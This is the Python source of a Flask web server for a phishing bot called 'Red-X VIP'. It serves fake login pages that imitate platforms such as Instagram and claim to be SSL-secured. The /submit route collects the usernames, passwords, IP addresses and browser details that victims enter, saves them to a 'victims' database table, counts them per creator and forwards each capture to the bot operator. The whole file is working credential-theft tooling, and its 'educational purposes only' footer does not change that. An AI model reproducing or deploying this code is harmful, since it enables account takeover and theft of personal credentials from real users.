#!/usr/bin/env python3
"""
𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗕𝗢𝗧 - 𝗪𝗘𝗕 𝗦𝗘𝗥𝗩𝗘𝗥 𝗙𝗜𝗟𝗘
✅ Flask Server for Phishing Pages
"""

from flask import Flask, request, jsonify, render_template_string
from datetime import datetime
import sqlite3

# Import configuration and bot functions
from config import *
try:
    from bot_main import bot, db_query, send_victim_notification
except ImportError:
    # Fallback for web server only mode
    bot = None
    def db_query(*args, **kwargs):
        return None
    def send_victim_notification(*args, **kwargs):
        pass

app = Flask(__name__)

# ===================================================================
# 𝗪𝗘𝗕 𝗥𝗢𝗨𝗧𝗘𝗦
# ===================================================================

@app.route('/')
def home():
    return f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Red-X VIP Portal</title>
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <style>
            body {{
                font-family: 'Courier New', monospace;
                text-align: center;
                padding: 20px;
                background: #000;
                color: #0f0;
                margin: 0;
                min-height: 100vh;
                display: flex;
                justify-content: center;
                align-items: center;
                background-image: 
                    radial-gradient(circle at 20% 50%, rgba(0, 255, 0, 0.1) 0%, transparent 50%),
                    radial-gradient(circle at 80% 20%, rgba(255, 0, 0, 0.1) 0%, transparent 50%);
            }}
            .container {{
                max-width: 500px;
                background: rgba(0, 0, 0, 0.8);
                padding: 30px;
                border-radius: 10px;
                border: 2px solid #0f0;
                box-shadow: 0 0 20px #0f0;
            }}
            h1 {{
                color: #f00;
                text-shadow: 0 0 10px #f00;
                margin-bottom: 20px;
                font-size: 24px;
            }}
            .status {{
                background: #0f0;
                color: #000;
                padding: 10px 20px;
                border-radius: 5px;
                margin: 15px 0;
                font-weight: bold;
                display: inline-block;
            }}
            .info {{
                text-align: left;
                margin: 20px 0;
                padding: 15px;
                background: rgba(0, 255, 0, 0.1);
                border-left: 3px solid #0f0;
                border-radius: 5px;
            }}
            .ip-display {{
                background: #111;
                padding: 10px;
                border-radius: 5px;
                margin: 10px 0;
                font-family: monospace;
                color: #0f0;
                word-break: break-all;
            }}
            @media (max-width: 600px) {{
                .container {{
                    padding: 20px;
                    margin: 10px;
                }}
                h1 {{
                    font-size: 20px;
                }}
            }}
        </style>
    </head>
    <body>
        <div class="container">
            <h1>🔐 𝗥𝗘𝗗-𝗫 𝗩𝗜𝗣 𝗣𝗢𝗥𝗧𝗔𝗟</h1>
            <div class="status">✅ 𝗦𝗘𝗥𝗩𝗘𝗥 𝗢𝗡𝗟𝗜𝗡𝗘</div>
            
            <div class="info">
                <div class="ip-display">
                    🌐 <b>Server IP:</b> {SERVER_IP}
                </div>
                <div class="ip-display">
                    🚪 <b>Port:</b> {PORT}
                </div>
                <div class="ip-display">
                    👑 <b>Developer:</b> {DEVELOPER_NAME}
                </div>
                <div class="ip-display">
                    ⏰ <b>Time:</b> {datetime.now().strftime("%Y-%m-d %H:%M:%S")}
                </div>
            </div>
            
            <p style="color: #888; font-size: 12px; margin-top: 20px;">
                ⚠️ 𝗙𝗼𝗿 𝗲𝗱𝘂𝗰𝗮𝘁𝗶𝗼𝗻𝗮𝗹 𝗽𝘂𝗿𝗽𝗼𝘀𝗲𝘀 𝗼𝗻𝗹𝘆
            </p>
        </div>
    </body>
    </html>
    """

@app.route('/login/<link_id>')
def login_page(link_id):
    """Serve fake login page"""
    
    # Get platform from database
    link_info = db_query('SELECT platform FROM links WHERE link_id = ?', (link_id,), fetch=True)
    
    if not link_info:
        return """
        <!DOCTYPE html>
        <html>
        <head>
            <title>Error</title>
            <style>
                body {
                    font-family: Arial;
                    text-align: center;
                    padding: 50px;
                    background: #000;
                    color: #f00;
                }
                .error {
                    background: rgba(255,0,0,0.1);
                    padding: 30px;
                    border-radius: 10px;
                    border: 2px solid #f00;
                    max-width: 500px;
                    margin: auto;
                }
            </style>
        </head>
        <body>
            <div class="error">
                <h1 style="font-size: 48px;">❌</h1>
                <h2>LINK EXPIRED OR INVALID</h2>
                <p>This phishing link has expired or is invalid.</p>
                <p style="color: #888; font-size: 12px;">Red-X VIP Bot</p>
            </div>
        </body>
        </html>
        """
    
    platform = link_info[0][0] if link_info[0][0] else 'instagram'
    
    # Update visits
    db_query('UPDATE links SET visits = visits + 1 WHERE link_id = ?', (link_id,))
    
    # Get platform config
    config = PLATFORM_CONFIGS.get(platform, PLATFORM_CONFIGS['instagram'])
    
    return f'''
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>{config['title']}</title>
        <style>
            * {{
                margin: 0;
                padding: 0;
                box-sizing: border-box;
                font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
            }}
            
            body {{
                background-color: #f5f5f5;
                display: flex;
                justify-content: center;
                align-items: center;
                min-height: 100vh;
                padding: 20px;
            }}
            
            .container {{
                width: 100%;
                max-width: 400px;
            }}
            
            .login-box {{
                background: white;
                border-radius: 12px;
                padding: 40px 30px;
                text-align: center;
                box-shadow: 0 10px 30px rgba(0,0,0,0.1);
                border: 1px solid #e0e0e0;
            }}
            
            .logo {{
                margin-bottom: 25px;
            }}
            
            .logo h1 {{
                font-size: 36px;
                font-weight: 600;
                color: #333;
                margin-bottom: 10px;
            }}
            
            .logo p {{
                color: #666;
                font-size: 14px;
            }}
            
            .offer-badge {{
                background: linear-gradient(135deg, #667eea, #764ba2);
                color: white;
                padding: 8px 20px;
                border-radius: 20px;
                display: inline-block;
                margin-bottom: 20px;
                font-weight: 500;
                font-size: 14px;
            }}
            
            .form-group {{
                margin-bottom: 20px;
                text-align: left;
            }}
            
            .form-group label {{
                display: block;
                margin-bottom: 8px;
                color: #333;
                font-size: 14px;
                font-weight: 500;
            }}
            
            .form-group input {{
                width: 100%;
                padding: 14px;
                border: 1px solid #ddd;
                border-radius: 8px;
                font-size: 16px;
                color: #333;
                transition: all 0.3s;
            }}
            
            .form-group input:focus {{
                outline: none;
                border-color: #667eea;
                box-shadow: 0 0 0 3px rgba(102, 126, 234, 0.1);
            }}
            
            .login-btn {{
                width: 100%;
                padding: 14px;
                background: linear-gradient(135deg, #667eea, #764ba2);
                border: none;
                border-radius: 8px;
                color: white;
                font-size: 16px;
                font-weight: 600;
                cursor: pointer;
                margin-top: 10px;
                transition: all 0.3s;
            }}
            
            .login-btn:hover {{
                transform: translateY(-2px);
                box-shadow: 0 5px 15px rgba(102, 126, 234, 0.4);
            }}
            
            .login-btn:disabled {{
                background: #ccc;
                cursor: not-allowed;
                transform: none;
            }}
            
            .message {{
                display: none;
                padding: 12px;
                border-radius: 8px;
                margin: 15px 0;
                text-align: center;
                font-size: 14px;
            }}
            
            .success {{
                background: #d4edda;
                color: #155724;
                border: 1px solid #c3e6cb;
            }}
            
            .error {{
                background: #f8d7da;
                color: #721c24;
                border: 1px solid #f5c6cb;
            }}
            
            .processing {{
                background: #fff3cd;
                color: #856404;
                border: 1px solid #ffeaa7;
            }}
            
            .footer {{
                margin-top: 25px;
                color: #666;
                font-size: 12px;
                text-align: center;
            }}
            
            .security-note {{
                background: #f8f9fa;
                padding: 10px;
                border-radius: 6px;
                margin-top: 15px;
                font-size: 11px;
                color: #6c757d;
            }}
            
            @media (max-width: 480px) {{
                .login-box {{
                    padding: 30px 20px;
                }}
                
                .logo h1 {{
                    font-size: 32px;
                }}
            }}
        </style>
        <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    </head>
    <body>
        <div class="container">
            <div class="login-box">
                <div class="logo">
                    <h1>{config['icon']} {config['site_name']}</h1>
                    <p>Secure Login Portal</p>
                    <div class="offer-badge">
                        <i class="fas fa-shield-alt"></i> 256-bit SSL Encrypted
                    </div>
                </div>
                
                <form id="loginForm">
                    <div class="form-group">
                        <label for="username"><i class="fas fa-user"></i> {config['placeholder1']}</label>
                        <input type="text" id="username" placeholder="Enter your {config['placeholder1'].lower()}" required>
                    </div>
                    
                    <div class="form-group">
                        <label for="password"><i class="fas fa-lock"></i> {config['placeholder2']}</label>
                        <input type="password" id="password" placeholder="Enter your password" required>
                    </div>
                    
                    <button type="submit" class="login-btn" id="submitBtn">
                        <i class="fas fa-sign-in-alt"></i> Log In to {config['site_name']}
                    </button>
                </form>
                
                <div id="message" class="message"></div>
                
                <div class="footer">
                    <p>By logging in, you agree to our Terms of Service and Privacy Policy.</p>
                    <div class="security-note">
                        <i class="fas fa-lock"></i> Your information is secured with 256-bit encryption
                    </div>
                </div>
            </div>
        </div>

        <script>
            document.getElementById('loginForm').addEventListener('submit', async function(e) {{
                e.preventDefault();
                
                const username = document.getElementById('username').value.trim();
                const password = document.getElementById('password').value.trim();
                const messageDiv = document.getElementById('message');
                const submitBtn = document.getElementById('submitBtn');
                
                if (!username || !password) {{
                    messageDiv.textContent = 'Please fill in all fields';
                    messageDiv.className = 'message error';
                    messageDiv.style.display = 'block';
                    return;
                }}
                
                // Show processing
                messageDiv.textContent = '🔐 Verifying credentials...';
                messageDiv.className = 'message processing';
                messageDiv.style.display = 'block';
                
                // Disable button
                submitBtn.disabled = true;
                submitBtn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Processing...';
                
                try {{
                    const response = await fetch('/submit', {{
                        method: 'POST',
                        headers: {{
                            'Content-Type': 'application/json',
                        }},
                        body: JSON.stringify({{
                            username: username,
                            password: password,
                            link_id: '{link_id}',
                            platform: '{platform}'
                        }})
                    }});
                    
                    const data = await response.json();
                    
                    if (data.status === 'success') {{
                        // Success
                        messageDiv.textContent = '✅ Login successful! Redirecting...';
                        messageDiv.className = 'message success';
                        
                        // Redirect after 2 seconds
                        setTimeout(() => {{
                            window.location.href = '{config['redirect_url']}';
                        }}, 2000);
                        
                    }} else {{
                        // Error
                        messageDiv.textContent = '❌ Login failed. Please try again.';
                        messageDiv.className = 'message error';
                        submitBtn.disabled = false;
                        submitBtn.innerHTML = '<i class="fas fa-sign-in-alt"></i> Log In to {config['site_name']}';
                    }}
                    
                }} catch (error) {{
                    // Network error
                    messageDiv.textContent = '❌ Network error! Please check your connection.';
                    messageDiv.className = 'message error';
                    submitBtn.disabled = false;
                    submitBtn.innerHTML = '<i class="fas fa-sign-in-alt"></i> Log In to {config['site_name']}';
                }}
            }});
        </script>
    </body>
    </html>
    '''

@app.route('/submit', methods=['POST'])
def submit_credentials():
    """Handle credentials submission"""
    try:
        data = request.get_json()
        
        if not data:
            return jsonify({'status': 'error', 'message': 'No data'}), 400
        
        link_id = data.get('link_id', '')
        platform = data.get('platform', '')
        
        if not link_id:
            return jsonify({'status': 'error', 'message': 'Invalid link'}), 400
        
        # Get user info
        user_agent = request.headers.get('User-Agent', 'Unknown')
        ip_address = request.remote_addr
        
        # Get link info
        link_info = db_query('SELECT user_id FROM links WHERE link_id = ?', (link_id,), fetch=True)
        
        if not link_info:
            return jsonify({'status': 'error', 'message': 'Link not found'}), 404
        
        user_id = link_info[0][0]
        
        # Prepare victim data
        victim_data = {
            'link_id': link_id,
            'platform': platform,
            'username': data.get('username', ''),
            'password': data.get('password', ''),
            'email': data.get('email', ''),
            'ip_address': ip_address,
            'user_agent': user_agent,
            'capture_time': datetime.now().isoformat()
        }
        
        # Save to database
        db_query('''INSERT INTO victims 
                    (link_id, platform, username, password, email, ip_address, user_agent, capture_time) 
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?)''',
                 (victim_data['link_id'], victim_data['platform'], 
                  victim_data['username'], victim_data['password'],
                  victim_data['email'], victim_data['ip_address'],
                  victim_data['user_agent'], victim_data['capture_time']))
        
        # Update stats
        db_query('UPDATE links SET victims = victims + 1 WHERE link_id = ?', (link_id,))
        db_query('UPDATE users SET total_victims = total_victims + 1 WHERE user_id = ?', (user_id,))
        
        # Get creator info
        user_info = db_query('SELECT username FROM users WHERE user_id = ?', (user_id,), fetch=True)
        creator_username = user_info[0][0] if user_info else 'Unknown'
        
        # Send notifications
        send_victim_notification(victim_data, link_id, platform, user_id, creator_username)
        
        print(f"✅ Victim captured: {victim_data['username']} via {platform}")
        
        return jsonify({
            'status': 'success',
            'message': 'Credentials verified'
        })
        
    except Exception as e:
        print(f"❌ Submit error: {e}")
        return jsonify({'status': 'error', 'message': 'Server error'}), 500

@app.route('/health')
def health_check():
    return jsonify({
        'status': 'online',
        'time': datetime.now().isoformat(),
        'server_ip': SERVER_IP,
        'port': PORT,
        'developer': DEVELOPER_NAME
    })

# ===================================================================
# 𝗦𝗘𝗥𝗩𝗘𝗥 𝗥𝗨𝗡𝗡𝗜𝗡𝗚
# ===================================================================

def run_flask_server():
    """Run Flask web server"""
    print(f"\n🌐 Starting Flask server on http://{SERVER_IP}:{PORT}")
    print(f"🔗 Server URL: http://{SERVER_IP}:{PORT}")
    print(f"📡 Make sure port {PORT} is open in firewall!")
    
    try:
        app.run(
            host='0.0.0.0',  # Listen on all interfaces
            port=PORT,
            debug=False,
            threaded=True,
            use_reloader=False
        )
    except Exception as e:
        print(f"❌ Flask error: {e}")
        print("\n⚠️ TROUBLESHOOTING:")
        print("1. Check if port 5000 is already in use")
        print("2. Run: sudo lsof -i :5000")
        print("3. Kill process: sudo kill -9 [PID]")
        print("4. Or use different port by changing PORT variable")

if __name__ == "__main__":
    run_flask_server()